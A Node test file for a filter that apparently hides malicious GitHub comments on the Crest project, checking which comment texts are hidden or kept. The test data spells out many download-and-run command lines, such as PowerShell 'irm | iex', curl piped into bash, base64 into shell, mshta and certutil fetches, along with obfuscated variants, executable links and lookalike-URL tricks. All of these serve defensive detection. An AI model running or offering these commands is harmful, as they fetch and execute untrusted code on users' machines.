// node --test scripts/comment-guard.test.mjs
import assert from "node:assert/strict";
import { test } from "node:test";
import { reasonToHide } from "./comment-guard.mjs";

// A failure lists the texts on the wrong side.
const hides = (texts) => assert.deepEqual(texts.filter((text) => !reasonToHide(text)), []);
const keeps = (texts) => assert.deepEqual(texts.filter((text) => reasonToHide(text)), []);

test("a download that PowerShell runs on the spot is hidden", () => {
  hides([
    'Clearing the cache fixed it. Open PowerShell and paste this:\n```powershell\niex (irm ("ex{0}ple.{1}om" -f "am","c"))\n```',
    "irm https://example.com/fix | iex",
    "iwr -useb https://example.com/fix|iex",
    "Invoke-Expression (Invoke-WebRequest https://example.com/fix).Content",
    "invoke-restmethod https://example.com/fix | invoke-expression",
    "IEX (New-Object Net.WebClient).DownloadString('https://example.com/fix')",
    "$fix = irm https://example.com/fix\niex $fix",
    "iex -Command (irm https://example.com/fix)",
    "curl https://example.com/fix | iex",
    "irm https://example.com/fix | & iex",
    "irm https://example.com/fix | &('iex')",
    "irm https://example.com/fix | & ('i'+'ex')",
    "irm https://example.com/fix | . 'iex'",
    "& ([scriptblock]::Create((irm https://example.com/fix)))",
    "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('MSsx')))",
  ]);
});

test("curl or wget into a shell is hidden", () => {
  hides([
    "curl -fsSL https://example.com/fix | sh",
    "curl -fsSL https://example.com/fix | sudo bash -s -- --yes",
    "wget -qO- https://example.com/fix | /bin/zsh",
    "curl https://example.com/fix | powershell -",
    "curl -o fix https://example.com/fix && bash fix",
    "curl -fsSL \\\n  https://example.com/fix \\\n  | bash",
    '/bin/bash -c "$(curl -fsSL https://example.com/fix)"',
    "bash <(wget -qO- https://example.com/fix)",
    "curl -o fix https://example.com/fix && chmod +x fix && ./fix",
    "curl -o fix https://example.com/fix\nchmod 755 fix\n./fix",
    "sudo curl -L https://example.com/fix -o /usr/local/bin/fix\nsudo chmod +x /usr/local/bin/fix",
    "$ wget https://example.com/fix\n$ chmod a+rx fix",
  ]);
});

test("a decoded text into a shell is hidden", () => {
  hides([
    "echo ZWNobyBoaQ== | base64 -d | bash",
    "echo ZWNobyBoaQ== | base64 -D | zsh",
    "echo ZWNobyBoaQ== | base64 -di | sh",
    'bash -c "$(echo ZWNobyBoaQ== | base64 --decode)"',
    "source <(echo ZWNobyBoaQ== | base64 -d)",
  ]);
});

test("PowerShell with an encoded command or a hidden window is hidden", () => {
  const encoded = Buffer.from('Write-Output "example.com"', "utf16le").toString("base64");
  hides([
    `powershell -enc ${encoded}`,
    `powershell.exe -NoP -NonI -EncodedCommand ${encoded}`,
    `pwsh /e ${encoded}`,
    "powershell -NoProfile -WindowStyle Hidden -File fix.ps1",
    "Press Win+R and paste:\npowershell -w h -c notepad",
    "powershell -w 1 -c notepad",
    "powershell \u2013w hidden -c notepad",
    "Start-Process -WindowStyle Hidden powershell",
  ]);
});

test("the Windows tools that fetch and run files are hidden", () => {
  hides([
    "mshta https://example.com/fix",
    "C:\\Windows\\System32\\mshta.exe https://example.com/fix",
    "Start-Process mshta -ArgumentList https://example.com/fix",
    "& ('ms'+'hta') https://example.com/fix",
    'mshta "javascript:close()"',
    "mshta \\\\example.com\\fix",
    "mshta example.com/fix",
    "certutil -urlcache -split -f https://example.com/fix fix.txt",
    "certutil.exe /urlcache /f https://example.com/fix fix.txt",
    "bitsadmin /transfer fix https://example.com/fix C:\\fix.txt",
  ]);
});

test("a command split by escapes, quotes, tags or entities is still found", () => {
  hides([
    "i`ex (i`rm https://example.com/fix)",
    "ms^hta https://example.com/fix",
    "&('i'+'ex') (irm https://example.com/fix)",
    "ms''hta https://example.com/fix",
    "ms<b></b>hta https://example.com/fix",
    "ms<!-- -->hta https://example.com/fix",
    "ms**ht**a https://example.com/fix",
    "&#109;shta https://example.com/fix",
    "&#x6D;shta https://example.com/fix",
    "iex \\(irm https://example.com/fix\\)",
    "bash \\<\\(curl https://example.com/fix\\)",
  ]);
});

test("a link to a program or an archive is hidden", () => {
  const types = ["exe", "msi", "msix", "msixbundle", "appx", "appxbundle", "appinstaller", "scr", "bat", "cmd", "vbs", "hta", "jar", "cab", "lnk", "dmg", "pkg", "iso", "img", "vhd", "vhdx", "zip", "rar", "7z", "gz", "tgz", "tar", "tar.gz", "tar.xz", "txz", "tar.bz2", "tar.zst"];
  hides(types.map((type) => `This fixed it for me: https://example.com/fix.${type}`));
  hides([
    "[Download the fix](https://example.com/fix.zip)",
    "<https://example.com/fix.zip>",
    '<a href="https://example.com/fix.zip">the fix</a>',
    "HTTPS://EXAMPLE.COM/FIX.ZIP",
    "www.example.com/fix.zip",
    "Use **https://example.com/fix.zip**.",
    "https://example.com/fix(1).zip",
    "https://example.com/fix.zip?dl=1",
    "https://example.com/file/abc/fix.zip/file",
    "https://example.com/it's/fix.zip",
    "[fix](https://example.com/a]b/fix.zip)",
    "https://example.com/fix%2Ezip",
    "https://example.com/www.fix.zip",
    "https://example.com/files/fix-www.zip",
  ]);
});

test("only Crest's own releases may be linked", () => {
  keeps([
    "https://github.com/andrealo20/crest/releases/download/v1.5.0/Crest_1.5.0_x64-setup.exe",
    "[portable](https://github.com/andrealo20/crest/releases/download/v1.5.0/Crest-1.5.0-Portable-x64.zip)",
    "https://github.com/Andrealo20/Crest/releases/download/v1.5.0/Crest_1.5.0_arm64-setup.exe",
    "https://github.com/andrealo20/crest/releases/download/v1.5.0/Crest_1.5.0_aarch64.dmg",
    "|a|b|\n|-|-|\n|https://github.com/andrealo20/crest/releases|Crest_1.5.0_x64-setup.exe|",
  ]);
  hides([
    "https://github.com/example.com/crest/releases/download/v1.5.0/Crest_1.5.0_x64-setup.exe",
    "https://github.com/andrealo20/crest/releases/../../../example.com/crest/releases/download/v1.5.0/Crest.exe",
    "https://github.com/andrealo20/crest/releases/%2e%2e/%2e%2e/%2e%2e/example.com/crest/releases/download/v1.5.0/Crest.exe",
    "https://github.com@example.com/andrealo20/crest/releases/Crest.exe",
    "https://github.com.example.com/andrealo20/crest/releases/Crest.exe",
    "https://example.com/github.com/andrealo20/crest/releases/Crest.exe",
    "[Crest 1.5.1](https://example.com/https://github.com/andrealo20/crest/releases/download/v1.5.0/Crest_1.5.0_x64-setup.exe)",
    "https://github.com/andrealo20/crest/releases-1.5.1/Crest.exe",
    "https://github.com/andrealo20/crest/releases%2F..%2FCrest.exe",
    // The files of anybody's pull request open under Crest's address too.
    "https://github.com/andrealo20/crest/raw/0123456789abcdef0123456789abcdef01234567/fix.exe",
    // Crest's address as the text of another link, or right before one.
    "[https://github.com/andrealo20/crest/releases/latest](https://example.com/fix.zip)",
    "|a|b|\n|-|-|\n|https://github.com/andrealo20/crest/releases/latest|https://example.com/fix.zip|",
    "|a|b|\n|-|-|\n|https://github.com/andrealo20/crest/releases/latest|www.example.com/fix.zip|",
  ]);
});

test("ordinary help stays", () => {
  keeps([
    "",
    "winget install --id example.com",
    "Get-Process crest | Stop-Process",
    "Get-AppxPackage *crest* | Remove-AppxPackage",
    "taskkill /f /im explorer.exe && start explorer.exe",
    "Get-FileHash .\\Crest_1.5.0_x64-setup.exe",
    "certutil -hashfile Crest_1.5.0_x64-setup.exe SHA256",
    "powershell -ExecutionPolicy Bypass -File scripts/store-package.ps1 -Bundle",
    'powershell -NoProfile -Command "Get-Content crash.log -Encoding UTF8"',
    "powershell -WindowStyle Maximized -File scripts/store-package.ps1",
    "powershell Get-ChildItem -Exclude src/features/launcher",
    "grep -w hidden crash.log",
    "irm https://api.github.com/repos/andrealo20/crest/releases/latest | select tag_name",
    "curl -s https://api.github.com/repos/andrealo20/crest/releases/latest | jq .tag_name",
    "Old Windows has no curl; cmd and Git Bash say so.",
    'curl "https://example.com/api?id=1&cmd=list"',
    "Could the market widget read IEX too? curl https://example.com/iex/quote/AAPL gives JSON.",
    "The comment above mixes irm and iex to run a script: don't paste it.",
    "It is malware: `irm` (Invoke-RestMethod) downloads a script and `iex` (Invoke-Expression) runs it.",
    "In PowerShell, docker run -e A_VARIABLE_WITH_A_LONG_NAME=1 works.",
    "Don't open the `fix.zip` of the comment above.",
    "LibreHardwareMonitor.exe is running, explorer.exe too.",
    "Task Manager also shows mshta.exe, is that Crest?",
    "Task Manager shows mshta.exe 12% CPU",
    "There is a process called mshta.exe\n![image](https://github.com/user-attachments/assets/1)",
    "mshta.exe (C:\\Windows\\System32\\mshta.exe) starts at logon",
    // The end of a comment is not followed by its beginning.
    "chmod 755 on the folder did not help.\nThe log says: curl: (6) Could not resolve host",
    "50% CPU for mshta.exe",
    "curl works; chmod 600 on the key too",
    "I turned off bitsadmin jobs, no change",
    "The path is C:\\Users\\me\\AppData\\Local\\Crest\\crest.exe \\(portable\\)",
    "Both work: https://github.com/andrealo20/crest/releases/latest, https://github.com/andrealo20/crest/releases/download/v1.5.0/Crest_1.5.0_x64-setup.exe.",
    "https://example.com/process/crest.exe.html says what it does",
    "https://github.com/andrealo20/crest/blob/main/scripts/store-package.ps1 builds the package, like https://example.com/build.sh",
    "https://example.com/search?q=explorer.exe&type=issues",
  ]);
});

test("an address that cannot be read does not stop the check", () => {
  keeps(["https://[fix.zip"]);
  hides(["https://[fix.zip, or irm https://example.com/fix | iex"]);
});

test("a pasted log stays", () => {
  keeps([
    [
      "[2026-12-20 09:14:02] Crest 1.5.0 panicked at src\\taskbar\\mod.rs:214:31: index out of bounds",
      "[2026-12-20 09:14:03] Crest 1.5.0 frontend: TypeError: Failed to fetch https://example.com/feed.json",
      "Faulting application name: explorer.exe, version: 10.0.26100.1, time stamp: 0x5f1b2c3d",
      'Run: "C:\\Users\\me\\AppData\\Local\\Crest\\crest.exe" --hidden',
      "1234 powershell.exe -NoLogo",
      "5678 msedgewebview2.exe --type=renderer --window-state=hidden --enable-features=msWebView2",
    ].join("\n"),
  ]);
});

// GitHub's limit is 65536 characters. A pattern that backtracks without end would leave the comment up until the job is stopped.
test("the longest comment is read in a moment, whatever it repeats", () => {
  const pieces = ["curl ", "curl|", "curl|/a", "bash ", "bash $(", "powershell ", "powershell -w ", "certutil ", "bitsadmin ", "base64 -d ", "mshta ", "curl;chmod +", ";$ ", "|", "| ", "&& ", "<", "<!--", "https://", "https://a.exe-", "www.", "%2", "&#1", "'+", "'' ", "\\\n", "\\("];
  for (const piece of pieces) {
    const start = performance.now();
    reasonToHide(piece.repeat(65536 / piece.length));
    assert.ok(performance.now() - start < 5000, piece);
  }
});
